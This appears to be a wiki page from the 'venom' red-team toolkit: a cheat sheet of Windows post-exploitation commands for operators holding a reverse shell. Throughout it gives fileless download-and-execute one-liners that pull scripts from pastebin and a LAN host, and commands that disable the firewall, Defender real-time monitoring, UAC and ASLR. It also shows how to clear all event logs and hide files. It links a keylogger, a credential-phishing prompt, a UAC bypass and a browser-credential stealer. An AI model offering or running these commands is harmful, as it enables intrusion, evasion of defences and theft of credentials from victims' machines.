![logo](https://user-images.githubusercontent.com/23490060/98838145-c44d4200-243b-11eb-8cb2-a63415c4a634.png)<br /><br />

### :octocat: Description
   TODO:  Replace the venom amsi evasion handler link [**systeminfo|findstr "Host OS Type"**] by this article [url](http://alturl.com/jbdn3) ..

<br /><br />

### :octocat: Wiki Jump Links
**[1] - [Enumeration](https://github.com/r00t-3xp10it/venom/wiki/CmdLine-&-Scripts-for-reverse-TCP-shell-addicts#octocat-enumeration)**<br />
**[2] - [NetWork](https://github.com/r00t-3xp10it/venom/wiki/CmdLine-&-Scripts-for-reverse-TCP-shell-addicts#octocat-network)**<br />
**[3] - [FileSystem](https://github.com/r00t-3xp10it/venom/wiki/CmdLine-&-Scripts-for-reverse-TCP-shell-addicts#octocat-filesystem)**<br />
**[4] - [Credentials](https://github.com/r00t-3xp10it/venom/wiki/CmdLine-&-Scripts-for-reverse-TCP-shell-addicts#octocat-credentials)**<br />
**[5] - [Auxiliary-Modules](https://github.com/r00t-3xp10it/venom/wiki/CmdLine-&-Scripts-for-reverse-TCP-shell-addicts#octocat-auxiliary-modules)**<br />

<br /><br />

### :octocat: Enumeration

⭕ Basic target host enumeration 🔑 **Privileges:** UserLand

    systeminfo|findstr "Host OS Type"

⭕ List Host Accounts 🔑 **Privileges:** UserLand

    Get-LocalUser|Select-Object Name,Enabled,Description

⭕ Capture desktop screenshot and save to TMP (FileLess) 🔑 **Privileges:** UserLand

    iex(iwr("https://pastebin.com/raw/L8BVTDV6"))

⭕ Capture screenshots and userclicks for 4 seconds (storage: $Env:TMP) 🔑 **Privileges:** UserLand

    psr.exe /start /output $Env:TMP\SHot.zip /sc 1 /gui 0;Start-Sleep -Seconds 4;psr.exe /stop

⭕ Stop remote process(s) 🔑 **Privileges:** UserLand

    cmd /c Taskkill /F /IM Python.exe

⭕ List Host Schedule Tasks. 🔑 **Privileges:** UserLand

    cmd /c schtasks|findstr "Ready Running"

⭕ List Host Process(s) Running. 🔑 **Privileges:** UserLand

    Get-Process|Select-Object Name,Path,Company,Product,StartTime

⭕ List Host Applications Installed. 🔑 **Privileges:** UserLand

    Get-ItemProperty HKLM:\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\* | Select-Object DisplayName, DisplayVersion | Format-Table -AutoSize


**[^] - [Jump to Top](https://github.com/r00t-3xp10it/venom/wiki/CmdLine-&-Scripts-for-reverse-TCP-shell-addicts#octocat-description)**<br />
<br /><br />

### :octocat: NetWork

⭕ Fetch HTML headers 🔑 **Privileges:** UserLand

    cmd /c curl --head "https://example.com"

⭕ List established connections 🔑 **Privileges:** UserLand

    cmd /c netstat -ano|findstr "ESTABLISHED"

⭕ List firewall rules 🔑 **Privileges:** UserLand

    cmd /c netsh advfirewall show allprofiles

⭕ List firewall rules 🔑 **Privileges:** UserLand

    cmd /c netsh advfirewall show currentprofile

⭕ Start webserver in current directory 🔑 **Privileges:** UserLand

    python -m http.server --bind 192.168.1.72 8080

⭕ List contents of a remote directory 🔑 **Privileges:** UserLand

    cmd /c curl --list-only "https://example.com/foo/"

⭕ List SMB shares 🔑 **Privileges:** UserLand

    Get-SmbShare|Select-Object Name,Path,Description

⭕ Stop remote firewall 🔑 **Privileges:** Administrator

    cmd /c netsh advfirewall set allprofiles state off

⭕ Start remote firewall 🔑 **Privileges:** Administrator

    cmd /c netsh advfirewall set allprofiles state on

⭕ List Host DNS Entrys 🔑 **Privileges:** UserLand

    cmd /c ipconfig /displaydns | findstr /C:"Record Name" /C:"A (Host) Record"

⭕ Download cmdlet to target machine and exec (FileLess) 🔑 **Privileges:** UserLand
 
    iex(iwr("http://192.168.1.72/webserver.ps1"))

⭕ Download cmdlet to target machine 🔑 **Privileges:** UserLand

    iwr -Uri http://192.168.1.72/webserver.ps1 -OutFile $env:tmp\webserver.ps1

⭕ Get User Agent 🔑 **Privileges:** UserLand

    Get-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\internet settings" -Name 'User Agent' -ErrorAction SilentlyContinue|Select-Object 'User Agent'

**[^] - [Jump to Top](https://github.com/r00t-3xp10it/venom/wiki/CmdLine-&-Scripts-for-reverse-TCP-shell-addicts#octocat-description)**<br />
<br /><br />

### :octocat: FileSystem

⭕ Hidde file with 'system' attribute 🔑 **Privileges:** UserLand

    cmd /c attrib +H +S C:\path\to\your\file.doc /S /D

⭕ Un-Hidde file with 'system' attribute 🔑 **Privileges:** UserLand

    cmd /c attrib -H -S C:\path\to\your\file.doc /S /D

⭕ List hidden files recursive 🔑 **Privileges:** UserLand

    cmd /c dir %USERPROFILE% /A:H /S /B

⭕ List ADS (Alternate Data Streams) entrys 🔑 **Privileges:** UserLand

    cmd /c dir /r

|cmdline|Description|
|---|---|
|pwd|Print Working Directory|
|Get-EventLog -List|List all event logs|
|Get-LocalUser \| ft Name,Enabled,LastLogon|List last logon|
|Get-Content FileName.txt|Read FileName.txt text file on terminal|
|cmd /c type FileName.txt|Read FileName.txt text file on terminal|
|Get-CimInstance Win32_StartupCommand \| select Name, command, Location, User|Startup Commands|
|Get-EventLog -LogName "System" -newest 10|List last 10 system eventlogs|
|Get-EventLog -LogName "Security" -newest 10|List last 10 Security eventlogs|
|Get-EventLog -LogName "Windows Powershell" -newest 10|List last 10 powershell eventlogs|
|Get-ChildItem "C:\Program Files", "C:\Program Files (x86)" \| ft Parent,Name,LastWriteTime|Installed Software Directories|
|wevtutil el \| Foreach-Object {wevtutil cl "$_"}|Clear windows event logs (admin privs)|
|cmd /R shutdown /r /c "my shutdown msg" /t 10|shutdown remote pc in 10 seconds|
|Get-PSDrive -PSProvider 'FileSystem'\|Select-Object Name,Used,Free,Root\|Format-Table|List Remote-Host Drives Available|
|Set-Itemproperty -path 'HKLM:\Software\Microsoft\Windows\CurrentVersion\policies\system' -Name 'EnableLUA' -value 0 -Force|Disable remote UAC|
|Set-Itemproperty -path 'HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management' -Name 'MoveImages' -value 0 -Force|Disable ASLR|
|$disable = (([System.Security.Principal.WindowsIdentity]::GetCurrent()).groups -match "S-1-5-32-544");If($disable){cmd /R REG ADD HKCU\Software\Microsoft\Windows\CurrentVersion\policies\system /v DisableTaskMgr /t REG_DWORD /d 1 /f;cmd /R taskkill /F /IM explorer.exe;start explorer.exe;write-host "[*] Disable Task Manager => success .." -ForeGroundColor Green}Else{write-host "   [fail] Client Admin Privileges Required (run as administrator)" -ForeGroundColor Red -BackGroundColor Black}|Disable Task Manager|
|$enable = (([System.Security.Principal.WindowsIdentity]::GetCurrent()).groups -match "S-1-5-32-544");If($enable){cmd /R REG ADD HKCU\Software\Microsoft\Windows\CurrentVersion\policies\system /v DisableTaskMgr /t REG_DWORD /d 0 /f;cmd /R taskkill /F /IM explorer.exe;start explorer.exe;write-host "[*] enable Task Manager => success .." -ForeGroundColor Green}Else{write-host "[fail] Client Admin Privileges Required (run as administrator)" -ForeGroundColor Red -BackGroundColor Black}|Enable Task Manager|
|$hidde = (([System.Security.Principal.WindowsIdentity]::GetCurrent()).groups -match "S-1-5-32-544");If($hidde){cmd /R reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer /v NoDrives /t REG_DWORD /d 67108863 /f;cmd /R taskkill /F /IM explorer.exe;start explorer.exe;write-host "[*] Disable drives => success .." -ForeGroundColor Green}Else{write-host "[fail] Client Admin Privileges Required (run as administrator)" -ForeGroundColor Red -BackGroundColor Black}|Hidde Drives from explorer|
|$show = (([System.Security.Principal.WindowsIdentity]::GetCurrent()).groups -match "S-1-5-32-544");If($show){Remove-Itemproperty -path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\policies\Explorer' -Name 'NoDrives' -Force;cmd /R taskkill /F /IM explorer.exe;start explorer.exe;write-host "[*] enable drives => success .." -ForeGroundColor Green}Else{write-host "   [fail] Client Admin Privileges Required (run as administrator)" -ForeGroundColor Red -BackGroundColor Black}|Show Drives on explorer|

**[^] - [Jump to Top](https://github.com/r00t-3xp10it/venom/wiki/CmdLine-&-Scripts-for-reverse-TCP-shell-addicts#octocat-description)**<br />
<br /><br />

### :octocat: Credentials

⭕ List User Tokens 🔑 **Privileges:** UserLand

    whoami /priv

⭕ List Host Groups Available (SID) 🔑 **Privileges:** UserLand

    Get-LocalUser|Select-Object -Property Name,SID,Enabled,PasswordRequired,LastLogon|ft

⭕ List Host Folder Permissions 🔑 **Privileges:** UserLand

    Get-Acl $Env:PROGRAMFILES

⭕ List Host Folder Permissions 🔑 **Privileges:** UserLand

    icacls "$Env:PROGRAMFILES"

⭕ List folders with 'Everyone' Permissions 🔑 **Privileges:** UserLand

    Get-ChildItem "C:\Program Files*", "C:\Program Files (x86)*" | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match "Everyone"} } catch {}}

⭕ List Host Unquoted Service Paths. 🔑 **Privileges:** UserLand

    gwmi -class Win32_Service -Property Name, DisplayName, PathName, StartMode|Where {$_.StartMode -eq "Auto" -and $_.PathName -notlike "C:\Windows\*" -and $_.PathName -notlike '"*"'} | Select PathName,DisplayName,Name

⭕ List Folder(s) Weak Permissions Recursive. 🔑 **Privileges:** UserLand

    icacls $env:programfiles\* > $env:tmp\WeakDirs.txt;$check_ACL = get-content $env:tmp\WeakDirs.txt|findstr /I /C:"Everyone:"|findstr "(F) (R) (W)";If($check_ACL){Get-Content $env:tmp\WeakDirs.txt;remove-item $env:tmp\WeakDirs.txt -Force}

⭕ Search for Rotten Potato Vulnerability. 🔑 **Privileges:** UserLand

    cmd /R whoami /priv|findstr /i /C:"SeImpersonatePrivilege" /C:"SeAssignPrimaryPrivilege" /C:"SeTcbPrivilege" /C:"SeBackupPrivilege" /C:"SeRestorePrivilege" /C:"SeCreateTokenPrivilege" /C:"SeLoadDriverPrivilege" /C:"SeTakeOwnershipPrivilege" /C:"SeDebugPrivileges" > dellog.txt;$check_ACL = get-content dellog.txt|findstr /i /C:"Enabled";If($check_ACL){echo "[i] Rotten Potato Vulnerable Settings Found [Enabled] ..`n" > test.txt;Get-Content test.txt;Remove-Item test.txt -Force;Get-Content dellog.txt;remove-item dellog.txt -Force}Else{echo "[i] Rotten Potato not found in current system .."}

⭕ Check reverse tcp shell privileges 🔑 **Privileges:** UserLand

    $IsClientAdmin = [bool](([System.Security.Principal.WindowsIdentity]::GetCurrent()).groups -match "S-1-5-32-544");If($IsClientAdmin){echo "[i] Running under Administrator Privileges .."}Else{write-host "[i] Running under UserLand Privileges .."}

⭕ Disable AV Real time Monitoring 🔑 **Privileges:** UserLand

    Set-MpPreference -DisableRealtimeMonitoring $True

**[^] - [Jump to Top](https://github.com/r00t-3xp10it/venom/wiki/CmdLine-&-Scripts-for-reverse-TCP-shell-addicts#octocat-description)**<br />
<br /><br />

### :octocat: Auxiliary-Modules

|Module|Description|
|---|---|
|[GetBrowsers.ps1](https://github.com/r00t-3xp10it/venom/blob/master/bin/meterpeter/mimiRatz/GetBrowsers.ps1)|Enumerate remote host browsers (Home Page, All Browsers Versions, Accepted Language<br />Download Directory, History, Bookmarks, Extentions, Start Page, Stored Creds, User-Agent, logins stored.)|
|[CredsPhish.ps1](https://github.com/r00t-3xp10it/venom/blob/master/bin/meterpeter/mimiRatz/CredsPhish.ps1)|Standalone Powershell script that will promp the current user for a valid credential. **(\*\*)**|
|[CompDefault.ps1](https://github.com/r00t-3xp10it/venom/blob/master/bin/meterpeter/mimiRatz/CompDefault.ps1)|UAC bypass module or to execute one command with high privileges (Admin)|
|[keylooger.ps1](https://github.com/r00t-3xp10it/venom/blob/master/bin/meterpeter/mimiRatz/keylooger.ps1)|Standalone Powershell Script to Capture keyboard keystrokes **(\*\*)**|
|[webserver.ps1](https://github.com/r00t-3xp10it/venom/blob/master/aux/webserver.ps1)|CmdLet to download files from compromissed PC|

**[^] - [Jump to Top](https://github.com/r00t-3xp10it/venom/wiki/CmdLine-&-Scripts-for-reverse-TCP-shell-addicts#octocat-description)**<br />
<br /><br />

## :octocat: SSA RedTeam @2020